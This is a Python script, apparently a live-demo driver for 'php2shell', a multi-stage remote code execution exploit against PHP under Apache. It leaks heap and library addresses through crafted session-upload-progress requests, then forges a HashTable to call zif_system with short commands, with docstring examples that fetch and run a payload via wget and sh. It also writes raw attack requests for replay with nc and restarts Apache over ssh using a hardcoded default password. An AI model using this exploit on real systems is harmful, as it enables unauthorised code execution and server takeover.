#!/usr/bin/env python3
"""php2shell, one stage at a time, for a live demo.

`php2shell-lab.py` runs the whole chain in one go, which is what the report
needs but not what a demo needs: the audience should see the leak, then the
second leak, then the command. This tool keeps the two leaked addresses in a
state file so each stage can be typed as its own command and its own output
read out loud.

    python3 attack/manual.py libphp --restart root@10.10.10.10
    python3 attack/manual.py chunk
    python3 attack/manual.py exec 'wget -P/tmp a'
    python3 attack/manual.py exec 'sh /tmp/index*'

Order matters and is not a preference:

  * stage 2 (libphp) needs a worker that has served no request yet, so it goes
    first, immediately after an Apache restart;
  * stage 1 (chunk) needs a fresh worker too, so it calls rotate() itself;
  * both leaked addresses stay valid for as long as the master keeps forking,
    so every later command reuses the same epoch. Restarting Apache throws them
    away -- re-run both leaks if you do.

The 14-byte limit is enforced here too: it is the point of the demo.
"""
from __future__ import annotations

import argparse
import importlib.util
import json
import os
import subprocess
import sys
import time
import urllib.error
import urllib.request

HERE = os.path.dirname(os.path.abspath(__file__))
REPO = os.path.join(HERE, "php2shell", "vendor", "php2shell-upstream")
STATE = os.path.join(HERE, "..", "out", "manual-state.json")

MAX_CMD = 14
HTDATA = 0x690D8
PADS = [(31, 31)] * 6
DEFAULT_TARGET = "http://10.0.0.1:443/index.php"


def load(path: str, name: str):
    spec = importlib.util.spec_from_file_location(name, path)
    mod = importlib.util.module_from_spec(spec)
    sys.path.insert(0, os.path.dirname(path))
    spec.loader.exec_module(mod)
    return mod


def offsets() -> tuple[int, int]:
    path = os.path.join(REPO, "out", "offsets.env")
    vals = {}
    if os.path.exists(path):
        for line in open(path, encoding="utf-8"):
            if "=" in line and not line.lstrip().startswith("#"):
                k, v = line.strip().split("=", 1)
                vals[k.strip()] = int(v.strip(), 0)
    return vals.get("ZIF_OFFSET", 0x465370), vals.get("DTOR_OFFSET", 0x65EB60)


def read_state() -> dict:
    try:
        with open(STATE, encoding="utf-8") as f:
            return json.load(f)
    except OSError:
        return {}


def write_state(state: dict) -> None:
    os.makedirs(os.path.dirname(os.path.abspath(STATE)), exist_ok=True)
    with open(STATE, "w", encoding="utf-8") as f:
        json.dump(state, f, indent=2)


def make_exploit(args, up, zif_off, dtor_off, cmd: str):
    t = up.Target(args.target, timeout=args.timeout)
    ex = up.Exploit(t, cmd=cmd, zif_offset=zif_off, dtor_offset=dtor_off,
                    htdata_offset=HTDATA, verbose=False, profile="bookworm")
    ex.stage3_pads = list(PADS)
    return ex


def restart_apache(host: str) -> None:
    print(f"[*] restarting apache on {host} (stage 2 needs an untouched worker)")
    subprocess.run(
        ["sshpass", "-p", os.environ.get("LAB_PASS", "SecureCorp2024"),
         "ssh", "-o", "StrictHostKeyChecking=no",
         "-o", "UserKnownHostsFile=/dev/null",
         "-o", "PubkeyAuthentication=no", host, "systemctl restart apache2"],
        check=False, capture_output=True, timeout=120)
    time.sleep(3)


def cmd_libphp(args) -> int:
    up = load(os.path.join(REPO, "exploit.py"), "p2s")
    zif_off, dtor_off = offsets()

    if args.restart:
        restart_apache(args.restart)

    print("[*] stage 2: leak the libphp base")
    print("    the worker writes a fake HashTable whose pDestructor it will later")
    print("    overwrite; the cookie comes back with that pointer still inside, and")
    print(f"    the value minus DTOR_OFFSET (0x{dtor_off:x}) is the library base")
    ex = make_exploit(args, up, zif_off, dtor_off, "id")
    for attempt in range(1, args.tries + 1):
        lib = ex.stage2()
        if lib:
            print(f"[+] libphp base = 0x{lib:x}  (attempt {attempt})")
            state = read_state()
            state.update(libphp=f"0x{lib:x}", target=args.target,
                         zif=f"0x{lib + zif_off:x}")
            write_state(state)
            return 0
        print(f"[-] attempt {attempt}: no leak (the worker was already dirty)")
        if args.restart:
            restart_apache(args.restart)
        else:
            ex.rotate()
    return 1


def cmd_chunk(args) -> int:
    up = load(os.path.join(REPO, "exploit.py"), "p2s")
    zif_off, dtor_off = offsets()

    print("[*] stage 1: leak the Zend MM chunk base")
    print("    a 4096-byte Set-Cookie overflows out of the session buffer and the")
    print("    pointers it drops are all inside one 2 MB Zend MM chunk; the mode of")
    print("    their page addresses is the chunk base")
    ex = make_exploit(args, up, zif_off, dtor_off, "id")
    for attempt in range(1, args.tries + 1):
        ex.rotate()
        chunk = ex.stage1()
        if chunk:
            print(f"[+] chunk base = 0x{chunk:x}  (attempt {attempt})")
            print(f"    fake HashTable will sit at 0x{chunk + HTDATA:x}")
            state = read_state()
            state.update(chunk=f"0x{chunk:x}", target=args.target)
            write_state(state)
            return 0
        print(f"[-] attempt {attempt}: leak missed")
    return 1


def cmd_exec(args) -> int:
    up = load(os.path.join(REPO, "exploit.py"), "p2s")
    zif_off, dtor_off = offsets()

    cmd = args.command
    if len(cmd.encode()) > MAX_CMD:
        print(f"[!] {len(cmd)} bytes; the 167-byte carrier allows at most "
              f"{MAX_CMD}", file=sys.stderr)
        print("    that is the whole point: fetch with a short command, then run "
              "the file", file=sys.stderr)
        return 2

    state = read_state()
    if "chunk" not in state or "libphp" not in state:
        print("[!] run the two leak stages first (libphp, then chunk)",
              file=sys.stderr)
        return 2
    chunk = int(state["chunk"], 16)
    lib = int(state["libphp"], 16)
    htdata = chunk + HTDATA
    zif = lib + zif_off

    print(f"[*] stage 3: overwrite PS(http_session_vars) and call zif_system")
    print(f"    fake HashTable  0x{htdata:x}   (chunk 0x{chunk:x} + 0x{HTDATA:x})")
    print(f"    zif_system      0x{zif:x}   (libphp 0x{lib:x} + 0x{zif_off:x})")
    print(f"    command         {cmd!r}  ({len(cmd)} bytes)")

    ex = make_exploit(args, up, zif_off, dtor_off, cmd)
    for attempt in range(1, args.tries + 1):
        ex.stage3(htdata, zif)
        print(f"    attempt {attempt}: request sent")
        if attempt < args.tries:
            ex.rotate()
            time.sleep(0.3)
    print("[*] done -- verify the effect yourself, e.g.")
    print(f"    curl -s {state.get('target', args.target).rsplit('/', 1)[0]}/p.txt")
    return 0


def _raw(host: str, body: bytes, boundary: bytes,
         extra: str = "") -> bytes:
    hdr = (f"POST /index.php HTTP/1.1\r\nHost: {host}\r\n{extra}"
           f"Content-Type: multipart/form-data; boundary={boundary.decode()}\r\n"
           f"Content-Length: {len(body)}\r\nConnection: close\r\n\r\n")
    return hdr.encode() + body


def dump_http(args, stage: str) -> int:
    """Write the raw HTTP requests for one stage, so a demo can replay them.

    Every stage is two requests: a priming POST that fills a 12 MB field and
    aborts the worker, then the measuring POST. The priming request is part of
    the technique, not setup, so it is written out too -- replaying only the
    second request produces a perfectly ordinary 200 and no leak.
    """
    import struct as _struct

    up = load(os.path.join(REPO, "exploit.py"), "p2s")
    zif_off, _ = offsets()
    ex = make_exploit(args, up, zif_off, 0x65EB60, args.command or "id")

    outdir = os.path.abspath(args.dump_dir)
    os.makedirs(outdir, exist_ok=True)

    def prime(kind: str) -> bytes:
        if kind == "chunk":
            parts = [{"name": f"p{i:04d}", "data": b"x"} for i in range(1001)]
        else:
            parts = [{"name": f"f{i:04d}"[:5], "data": b"x" * 39}
                     for i in range(1001)]
        parts += [{"name": "PHPSESSID", "data": b"\x00"},
                  {"name": "PHP_SESSION_UPLOAD_PROGRESS", "data": b"pwn"},
                  ex._file_part(), ex._big_field()]
        return _raw(args.host, up.build_multipart(parts, b"S" * 17), b"S" * 17)

    if stage == "chunk":
        parts = [{"name": "PHPSESSID", "data": up.SID},
                 {"name": "PHP_SESSION_UPLOAD_PROGRESS", "data": b"pwn"}]
        for i in range(841):
            parts.append({"name": str(1000 + i),
                          "data": (f"v{i:04d}" + "x" * 44)[:48].encode()})
        forge = bytearray(b"A" * 79)
        _struct.pack_into("<Q", forge, 0x10, 0x1000)
        forge[0x18] = ord("L")
        parts.append({"name": "1999", "data": bytes(forge)})
        files = [("1a-prime.raw", prime("chunk")),
                 ("1b-measure.raw",
                  _raw(args.host, up.build_multipart(parts, b"B" * 10), b"B" * 10))]
    elif stage == "libphp":
        parts = [{"name": "PHPSESSID", "data": up.SID},
                 {"name": "PHP_SESSION_UPLOAD_PROGRESS", "data": b"pwn"}]
        for i in range(983):
            cnt = 16 if i == 406 else 1
            for j in range(cnt):
                parts.append({"name": f"a{i:04d}[{j}]", "data": b"x" * 16})
        files = [("2a-prime.raw", prime("libphp")),
                 ("2b-measure.raw",
                  _raw(args.host, up.build_multipart(parts, b"B" * 10), b"B" * 10))]
    else:
        if not (args.chunk and args.libphp):
            print("[!] exec needs --chunk and --libphp", file=sys.stderr)
            return 2
        htdata = int(args.chunk, 16) + HTDATA
        zif = int(args.libphp, 16) + zif_off
        ex.cmd = (args.command or "id").encode()
        ht, _ = ex._fake_payload(htdata, zif)

        parts = [{"name": "PHPSESSID", "data": b"a" * 19},
                 {"name": "PHP_SESSION_UPLOAD_PROGRESS", "data": b"p" * 3}]
        for i, (nl, vl) in enumerate(PADS):
            parts.append({"name": (f"p{i:0{nl - 1}d}" if nl > 0 else "")[:nl],
                          "data": b"V" * vl})
        parts += [ex._file_part(), ex._big_field()]
        # The Cookie header stops php_session_initialize from allocating the
        # Set-Cookie header at PS(http_session_vars)+16, which would clobber
        # the fake reference before the destructor runs.
        a = _raw(args.host, up.build_multipart(parts, b"S" * 17), b"S" * 17,
                 extra=f"Cookie: PHPSESSID={'a' * 32}\r\n")

        bparts = [{"name": "PHPSESSID", "data": up.SID},
                  {"name": "PHP_SESSION_UPLOAD_PROGRESS", "data": b"pwn"}]
        carrier = _struct.pack("<II", 1, 0x1A) + _struct.pack("<Q", htdata)[:7]
        for i in range(2):
            bparts.append({"name": f"f{i:02d}", "data": b"F" * 15})
        bparts.append({"name": "g00", "data": carrier})
        for i in range(15):
            bparts.append({"name": f"a{i:030d}"[:31], "data": ht})
        files = [("3a-prime.raw", a),
                 ("3b-fire.raw",
                  _raw(args.host, up.build_multipart(bparts, b"B" * 10),
                       b"B" * 10))]

    for name, data in files:
        path = os.path.join(outdir, name)
        with open(path, "wb") as f:
            f.write(data)
        print(f"[*] {path}  ({len(data)} bytes)")
    print()
    print("[+] replay, in this order:")
    for name, _ in files:
        print(f"    nc {args.host.split(':')[0]} {args.host.split(':')[1]} "
              f"< {os.path.join(outdir, name)}")
    return 0


def main() -> int:
    ap = argparse.ArgumentParser(
        description="php2shell stage by stage, for demoing it live")
    ap.add_argument("--target", default=DEFAULT_TARGET)
    ap.add_argument("--timeout", type=float, default=30.0)
    ap.add_argument("--tries", type=int, default=3)
    sub = ap.add_subparsers(dest="cmd", required=True)

    p = sub.add_parser("libphp", help="stage 2: leak the libphp base (run first)")
    p.add_argument("--restart", default="",
                   help="ssh user@host: restart apache first (stage 2 needs a "
                        "worker that has served nothing)")
    p.set_defaults(func=cmd_libphp)

    p = sub.add_parser("chunk", help="stage 1: leak the Zend MM chunk base")
    p.set_defaults(func=cmd_chunk)

    p = sub.add_parser("exec", help=f"stage 3: run a command (max {MAX_CMD} bytes)")
    p.add_argument("command")
    p.set_defaults(func=cmd_exec)

    p = sub.add_parser("dump", help="write the raw HTTP request for one stage")
    p.add_argument("stage", choices=("libphp", "chunk", "exec"))
    p.add_argument("--dump-dir", default=os.path.join(HERE, "..", "out", "raw"))
    p.add_argument("--host", default="10.0.0.1:443")
    p.add_argument("--chunk", default="", help="stage 3: leaked chunk base")
    p.add_argument("--libphp", default="", help="stage 3: leaked libphp base")
    p.add_argument("--command", default="")
    p.set_defaults(func=lambda a: dump_http(a, a.stage))

    args = ap.parse_args()
    return args.func(args)


if __name__ == "__main__":
    sys.exit(main())
